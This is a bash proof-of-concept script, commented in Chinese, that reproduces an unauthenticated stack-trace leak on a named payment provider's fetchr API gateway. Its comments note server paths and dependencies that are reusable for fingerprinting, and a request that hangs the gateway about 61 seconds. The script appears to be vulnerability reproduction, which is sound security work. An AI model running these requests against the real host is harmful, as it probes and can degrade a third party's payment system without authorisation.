#!/usr/bin/env bash
# Express Connect（Gigadat PSP）fluxible-fetchr 网关 /x-api
# 未注册资源 ⇒ Express 默认错误页未屏蔽 ⇒ 完整 Node.js 堆栈（绝对路径/模块清单/源码行号）
# 用法: HOST=interac.express-connect.com bash express_connect_x_api_error_stack_leak.sh
# 前置: 无需 cookie / Bearer / API key；本机有代理必须 --noproxy '*' 直连

HOST="${HOST:-interac.express-connect.com}"
URL="https://${HOST}/x-api/deposits"

# fetchr 请求体：resource 字段必须与 URL 末段同名。
# 这里故意用一个未注册的复数资源名 deposits（已注册的是单数 deposit）。
BODY='{"body":{},"context":{},"operation":"read","params":{},"resource":"deposits"}'

# ---- 1) 触发未注册资源错误分支（期望 400 + 约 2.2KB 堆栈）-------------------
curl -sS -k --noproxy '*' --max-time 90 -D - \
  -H 'Content-Type: application/json' \
  -H 'X-Requested-With: XMLHttpRequest' \
  -H "Origin: https://${HOST}" \
  --data-binary "$BODY" "$URL" | tee ec_deposits_stack.txt

# ---- 2) 稳定性：同一条再发一次，字节数与 sha256 应完全一致 -------------------
curl -sS -k --noproxy '*' --max-time 90 -o ec_deposits_stack2.txt \
  -H 'Content-Type: application/json' \
  -H 'X-Requested-With: XMLHttpRequest' \
  --data-binary "$BODY" "$URL"
sha256sum ec_deposits_stack.txt ec_deposits_stack2.txt

# ---- 3) 对照：已注册资源走会话闸，回 Unauthorized User 且不抛栈 -------------
# 证明栈泄露只来自“资源未注册”的异常分支，不是整站 debug 模式。
curl -sS -k --noproxy '*' --max-time 90 -D - \
  -H 'Content-Type: application/json' \
  -H 'X-Requested-With: XMLHttpRequest' \
  --data-binary '{"body":{},"context":{},"operation":"read","params":{"options":"fetchDeposits","page":1,"filters":{}},"resource":"deposit"}' \
  "https://${HOST}/x-api/deposit"

# ============================ 判据 =========================================
# 成立（2026-11-10 实测形态，2244 字节）：
#   HTTP/1.1 400 Bad Request
#   HttpError: Resource "deposits" is not registered
#       at create (/usr/src/app/node_modules/fumble/libs/fumble.http.js:11:12)
#       at Object.createMethod [as badRequest] (/usr/src/app/node_modules/fumble/libs/fumble.http.js:16:16)
#       at badResourceError (/usr/src/app/node_modules/fetchr/libs/fetcher.js:75:31)
#       at Object.callee$0$0$ (/usr/src/app/server.js:136:3)
#       ... express/lib/router、morgan、regenerator-runtime/runtime.js
# 不成立：
#   500 {"output":{"message":"Unauthorized User"}}（约 900B）→ 该资源有会话闸，没有栈
#   404 / HTML / 网关错误页 → 路径、Host 或 SNI 不对
#
# 可直接复用的情报：
#   * 应用根目录 /usr/src/app，入口 /usr/src/app/server.js，错误由 fumble.HttpError 统一构造
#   * fetchr 在 fetcher.js:75 调 badResourceError，说明资源注册表由服务端 fetchr 维护
#   * 依赖清单：fumble、fetchr、express、morgan、regenerator-runtime（可据此对版本做指纹）
#
# 失败常见原因：
#   * 漏 Content-Type: application/json → 网关 4xx，无栈
#   * resource 字段与 URL 末段不一致 → fetchr 路由不到
#   * 本地代理/出口导致 SNI 与 Host 不一致 → 拿到默认站点或网关页，务必 --noproxy '*'
#
# 附带面（只用小样本，别放大）：POST /x-api/deposit，operation=read 但 params 里不给/给错 options
# 会被挂起约 61s，最终 ALB 504 —— 未认证资源占用原语，非本条目主结论。
